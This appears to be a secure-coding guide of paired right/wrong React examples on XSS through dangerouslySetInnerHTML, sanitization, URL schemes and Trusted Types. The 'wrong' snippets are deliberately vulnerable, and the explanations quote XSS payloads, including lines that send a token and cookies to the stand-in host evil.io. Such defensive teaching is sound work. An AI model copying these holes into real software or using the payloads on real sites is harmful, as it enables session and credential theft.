# jbe-30yr examples — security.md § xss-and-dangerouslysetinnerhtml

### §1 — Render user-supplied values as JSX expressions so React escapes them; never interpolate raw user input through `dangerouslySetInnerHTML` or build HTML strings.
**Simple — right**
```tsx
function UserName({ name }: { name: string }) {
  return <span>{name}</span> // React escapes; a name of `<img src=x onerror=alert(1)>` renders as inert text
}
```
**Simple — wrong** — violates: "never interpolate raw user input through `dangerouslySetInnerHTML` or build HTML strings for it"
```tsx
function UserName({ name }: { name: string }) {
  return <div dangerouslySetInnerHTML={{ __html: `<b>${name}</b>` }} />
}
```
Why it fails: `name` is user input, and building an HTML string with template literals and feeding it to `dangerouslySetInnerHTML` calls the HTML parser on untrusted text. An attacker submits `name = <img src=x onerror=fetch('//evil.io/'+localStorage.getItem('token'))>` and React executes it inside the document, giving the same origin to the attacker script. The JSX-expression form is the only safe default because React escapes the value to text before the parser sees it.

**Complex — right**
```tsx
// React 19 / Vite 8 / TS 6 — every user-supplied field renders as a JSX expression.
import { useQuery } from "@tanstack/react-query"

export function ClientSummary({ clientId }: { clientId: string }) {
  const { data } = useQuery({
    queryKey: ["client", clientId],
    queryFn: () => getClient(clientId),
  })
  return (
    <dl className="grid grid-cols-2 gap-2 text-sm">
      <dt>{t("client.name")}</dt>
      <dd>{data?.name}</dd>                      {/* escaped */}
      <dt>{t("client.email")}</dt>
      <dd>{data?.primary_contact_email}</dd>      {/* escaped */}
      <dt>{t("client.reg_number")}</dt>
      <dd>{data?.company_reg}</dd>                {/* escaped */}
    </dl>
  )
}
```
**Complex — wrong**
```tsx
export function ClientSummary({ clientId }: { clientId: string }) {
  const { data } = useQuery({
    queryKey: ["client", clientId],
    queryFn: () => getClient(clientId),
  })
  return (
    <dl className="grid grid-cols-2 gap-2 text-sm">
      <dt>{t("client.name")}</dt>
      <dd dangerouslySetInnerHTML={{ __html: data?.name ?? "" }} />
    </dl>
  )
}
```
Why it fails: `data.name` comes from the tenant database — a field clients (or a compromised supplier) typed freely. Wrapping it in `dangerouslySetInnerHTML` downgrades a plain-text column into an HTML injection sink: a stored payload such as `<svg onload=steal()>` executes for every user who opens the client page, a stored-XSS one-shot. No feature needs `name` to be HTML, so the JSX-expression form (`<dd>{data?.name}</dd>`, as in `ui/src/.../delivery-address-form.tsx` which treats extracted text as plain strings) preserves the escaping React gives for free.

### §2 — Treat `dangerouslySetInnerHTML` as last resort, exclusively for markup from a completely trusted source; never assume stored/database content is safe.
**Simple — right**
```tsx
// Only trusted, non-user-authored markup reaches the sink. Compiled translation strings, hard-coded templating, etc.
const SAFE_TERMINOLOGY = `<b>Net 30</b>`
export function TermDefinition() {
  return <p dangerouslySetInnerHTML={{ __html: SAFE_TERMINOLOGY }} />
}
```
**Simple — wrong** — violates: "never assume stored/database user content is safe to inject"
```tsx
const body = getRow("delivery_notes").content // stored in DB, authored via a rich-text editor
export function DeliveryNotes() {
  return <p dangerouslySetInnerHTML={{ __html: body }} />
}
```
Why it fails: "stored in the database" is not the same as "trusted." The row was authored by a user/tenant through a rich-text editor tenancy that can accept arbitrary markup, and nobody sanitized it at write time. On render, the raw stored string is handed straight to the HTML parser, so a previously-persisted `<img onerror=…>` executes. Stored ≠ trusted: the sink must be gated by a policy that says this exact source is trusted, not by where the value happens to live.

**Complex — right**
```tsx
// portal.tsx:1238/1244 render tenant-authored rich text — but ONLY after the API layer
// has hardened the payload and the renderer re-sanitizes at the point of use.
import DOMPurify from "dompurify"

export function PortalNotes({ quote }: { quote: Quote }) {
  const safeNotes = useMemo(
    () => DOMPurify.sanitize(quote.tenant_delivery_notes_text ?? "", {
      ALLOWED_TAGS: ["p", "b", "i", "a", "ul", "ol", "li"],
      ALLOWED_ATTR: ["href", "target", "rel"],
    }),
    [quote.tenant_delivery_notes_text],
  )
  return (
    <div
      className="text-sm text-muted-foreground leading-relaxed break-words"
      dangerouslySetInnerHTML={{ __html: safeNotes }}
    />
  )
}
```
**Complex — wrong**
```tsx
export function PortalNotes({ quote }: { quote: Quote }) {
  return (
    <div
      className="text-sm text-muted-foreground leading-relaxed break-words"
      dangerouslySetInnerHTML={{ __html: quote.tenant_delivery_notes_text }}
    />
  )
}
```
Why it fails: this is the literal shape at `ui/src/features/portal/pages/portal.tsx:1236-1239` — a raw DB field piped straight into `dangerouslySetInnerHTML` with no sanitizer. `tenant_delivery_notes_text` is tenant-authored rich text, i.e. not a "completely trusted source." If any tenant auth path ever accepts an unsanitized payload (or a compromised tenant account pastes a payload), every portal visitor who opens that quote runs it. The rule does not forbid the sink for management-authored template text; it forbids assuming a DB column is safe. Gate it: sanitize at the precise render point (see §4) before the value reaches `__html`.

### §3 — Sanitize untrusted HTML with DOMPurify BEFORE it enters `dangerouslySetInnerHTML`; never feed raw unsanitized HTML.
**Simple — right**
```tsx
import DOMPurify from "dompurify"
export function Note({ html }: { html: string }) {
  return <div dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(html) }} />
}
```
**Simple — wrong** — violates: "never feed raw, unsanitized HTML and trust it 'will be fine.'"
```tsx
export function Note({ html }: { html: string }) {
  return <div dangerouslySetInnerHTML={{ __html: html }} />
}
```
Why it fails: the component renders whatever string it is handed as HTML with zero sanitization. The "I'm sure it's fine" reliance means a single unguarded caller (a field where a user typed a link, a pasted email body, a webhook payload) becomes a script-execution vector. Sanitization is not optional polish; it is the boundary that converts an untrusted string into HTML that cannot carry `<script>` or event-handler attributes, and it must run on this untrusted value.

**Complex — right**
```tsx
// RichTextRenderer is the reference implementation: DOMPurify with an allowlist,
// memoized so sanitization is deterministic, then handed to the sink — and never mutated.
// See ui/src/features/insights/components/renderers/rich-text-renderer.tsx:38-44.
import { useMemo } from "react"
import DOMPurify from "dompurify"

const ALLOWED_TAGS = ["b", "i", "u", "p", "strong", "em", "ul", "ol", "li", "a", "img"]
const ALLOWED_ATTR = ["href", "target", "rel", "src", "alt", "width", "height"]

export function RichPreview({ body }: { body: string }) {
  const safeBody = useMemo(
    () => DOMPurify.sanitize(body, { ALLOWED_TAGS: ALLOWED_TAGS, ALLOWED_ATTR: ALLOWED_ATTR }),
    [body],
  )
  return <div className="prose prose-sm" dangerouslySetInnerHTML={{ __html: safeBody }} />
}
```
**Complex — wrong**
```tsx
export function RichPreview({ body }: { body: string }) {
  return <div className="prose prose-sm" dangerouslySetInnerHTML={{ __html: body }} />
}
```
Why it fails: `body` is the raw HTML payload of an insight widget. Without the DOMPurify pass it enters the parser as-authored; a crafted body containing `<img src=x onerror=document.location='//evil.io/?c='+document.cookie>` or `<script src=…>` executes with the app's origin. The right version uses the exact pattern already proven in `rich-text-renderer.tsx:38-44` — a memoized `DOMPurify.sanitize(body, {ALLOWED_TAGS, ALLOWED_ATTR})` — so only the allowlisted tags/attrs survive and script, `onerror`, `javascript:` hrefs and inline event handlers are stripped before React ever parses the markup.

### §4 — Re-sanitize HTML at the exact point of rendering and never mutate sanitized output afterward — appending/editing voids the sanitization.
**Simple — right**
```tsx
import DOMPurify from "dompurify"
export function Article({ html }: { html: string }) {
  // Sanitize here, at the render point, on the final string that will be inserted.
  return <div dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(html) }} />
}
```
**Simple — wrong** — violates: "never mutate sanitized output afterward — appending or editing the sanitized HTML string void sanitization"
```tsx
const clean = DOMPurify.sanitize(src) // sanitized once, far away
export function Article({ suffix }: { suffix: string }) {
  // Appending untrusted content to already-sanitized HTML re-inserts the vulnerability.
  return <div dangerouslySetInnerHTML={{ __html: `${clean}${suffix}` }} />
}
```
Why it fails: sanitization is a property of the exact string that reaches the parser. The component sanitized `src` once, but then concatenated `suffix` onto it at render time — the appended portion never went through DOMPurify, so `<img onerror=…>` in `suffix` executes. Re-sanitizing at the render point, and only using the output as-is, is the only ordering that guarantees the string placed into `__html` passed the allowlist.

**Complex — right**
```tsx
import { useMemo } from "react"
import DOMPurify from "dompurify"

export function CommentBody({ comment }: { comment: Comment }) {
  // Single source of truth: sanitize the FULL final string here, memoized, and render it verbatim.
  const finalBody = useMemo(() => DOMPurify.sanitize(comment.body_html), [comment.body_html])
  return <div className="prose prose-sm" dangerouslySetInnerHTML={{ __html: finalBody }} />
}
```
**Complex — wrong**
```tsx
import DOMPurify from "dompurify"
const sanitizedCached = new WeakMap<Comment, string>()
export function CommentBody({ comment }: { comment: Comment }) {
  let body = sanitizedCached.get(comment) ?? DOMPurify.sanitize(comment.body_html)
  body = body.replace("%ACTOR%", comment.actor_name) // ✗ mutate sanitized output with user data
  sanitizedCached.set(comment, body)
  return <div className="prose prose-sm" dangerouslySetInnerHTML={{ __html: body }} />
}
```
Why it fails: the sanitized string is pooled in a cache, then `comment.actor_name` — user-authored, free text — is spliced into it with `String.prototype.replace` before render. That injected slice bypassed DOMPurify, so an actor name of `<svg onload=cookieExfil()>` becomes live markup. The mutation also poisons the cache for every future render of the same comment. The right form keeps sanitization at the render point on the complete final string and never post-edits it; caching is fine only if it stores the already-final, already-sanitized string and never re-builds it with untrusted fragments.

### §5 — Escape/encode dynamic content in `href`/`src` attributes and validate the URL scheme; block `javascript:` and `data:` URIs derived from user input.
**Simple — right**
```tsx
const SAFE_SCHEMES = /^(https?:|mailto:)$/i
export function Link({ href, label }: { href: string; label: string }) {
  // react-hook-form/zod already ran in the form; here we validate on render too.
  if (!SAFE_SCHEMES.test(href.split(/[#?]/)[0] ?? "")) return <span>{label}</span>
  return <a href={href} rel="noreferrer noopener">{label}</a>
}
```
**Simple — wrong** — violates: "validate the URL scheme before use; block `javascript:` and `data:` URIs derived from user input"
```tsx
export function Link({ href, label }: { href: string; label: string }) {
  return <a href={href}>{label}</a>
}
```
Why it fails: `href` is user-derived, and React does not block dangerous URL schemes in `href` — it will happily render `<a href="javascript:alert(document.cookie)">`. Clicking the link runs the `javascript:` URL with the page origin, which is script execution. The right path validates the scheme (whitelist `http/https/mailto`, reject `javascript:` and `data:`) and applies `rel="noreferrer noopener"` on external links before the value reaches the attribute.

**Complex — right**
```tsx
// zod 4 schema runs at the form boundary; render-time scheme check is a second gate.
const urlSchema = z.string().refine(
  (v) => /^(https?:)\/\//i.test(v) || v.startsWith("/") || v.startsWith("mailto:"),
  { message: "Invalid URL scheme" },
)

export function ProfileLink({ url }: { url: string }) {
  const parsed = urlSchema.safeParse(url)
  const safe = parsed.success
    ? parsed.data
    : "/"                                // reject javascript:/data: before they reach href
  return (
    <a href={safe} className="text-primary underline" target="_blank" rel="noreferrer noopener">
      {t("profile.website")}
    </a>
  )
}
```
**Complex — wrong**
```tsx
export function ProfileLink({ url }: { url: string }) {
  return (
    <a href={url} className="text-primary underline" target="_blank">
      {t("profile.website")}
    </a>
  )
}
```
Why it fails: a profile "website" field is free-form user input surfaced in a link. If the value is `javascript:stealSession()`, React renders that as the href verbatim — scheme validation happens nowhere — and clicking it is same-origin script execution. `data:text/html;base64,...` is likewise allowed by default. The right approach runs a zod 4 refine at the data boundary AND clips back to a safe fallback at render, so only `https://`, rooted relative, or `mailto:` values ever reach the `href` attribute.

### §6 — Set `require-trusted-types-for 'script'` CSP so only sanitized content reaches dangerous DOM APIs; do not rely on ad-hoc sanitization while leaving `innerHTML` sinks unenforced.
**Simple — right**
```tsx
// index.html — strict CSP with a policy that admits only assigned-sanitized HTML.
/* <meta http-equiv="Content-Security-Policy"
   content="require-trusted-types-for 'script'; script-src 'self' 'nonce-...'; object-src 'none'; base-uri 'none'"> */
```
**Simple — wrong** — violates: "do not rely on ad-hoc sanitization while leaving `innerHTML` sinks unenforced"
```html
<!-- No require-trusted-types-for: innerHTML/dangerouslySetInnerHTML sinks run with only
     per-call DOMPurify discipline as the guard. -->
<meta http-equiv="Content-Security-Policy" content="script-src 'self'">
```
Why it fails: with no `require-trusted-types-for 'script'`, the page's CSP polices `script-src` but does nothing about `innerHTML` / `dangerouslySetInnerHTML` assignments. Any code that forgets a DOMPurify call still reaches the sink unconstrained — ad-hoc sanitization is a convention, not an enforcement. Trusted Types makes the browser refuse to pass an arbitrary string to an HTML sink, so violating the discipline becomes a hard CSP violation instead of a silent XSS.

**Complex — right**
```tsx
// React 19 + Vite 8 + TS 6 — a Trusted Types policy that mirrors DOMPurify's allowlist.
import DOMPurify from "dompurify"

const tt = window.trustedTypes?.createPolicy("quotery-html", {
  createHTML: (s: string) => DOMPurify.sanitize(s, {
    ALLOWED_TAGS: ["b", "i", "p", "a", "ul", "ol", "li", "img"],
    ALLOWED_ATTR: ["href", "target", "rel", "src", "alt"],
  }),
})

export function RichBody({ body }: { body: string }) {
  // Trusted Types: only this policy (DOMPurify behind it) may build HTML.
  const html = tt ? tt.createHTML(body) : DOMPurify.sanitize(body)
  return <div dangerouslySetInnerHTML={{ __html: html }} />
}
```
**Complex — wrong**
```tsx
export function RichBody({ body }: { body: string }) {
  // No require-trusted-types-for in CSP, no policy:
  // dangerouslySetInnerHTML is handed user HTML directly and the sink is unenforced.
  return <div dangerouslySetInnerHTML={{ __html: body }} />
}
```
Why it fails: with neither `require-trusted-types-for 'script'` nor a policy, the sink is unenforced — the whole safety story rests on each caller happening to sanitize. The CSP directive plus a policy makes the browser the runtime enforcer: it refuses any non-TrustedTypes string assigned to `__html`, so the DOMPurify policy is the only gate that can ever construct HTML. The fallback (`: DOMPurify.sanitize(body)`) covers browsers without `trustedTypes` while production CSP still hard-fails `innerHTML` misuse. This mirrors the project's `rich-text-renderer.tsx` sink but upgrades the ad-hoc DOMPurify call into CSP-enforced policy.
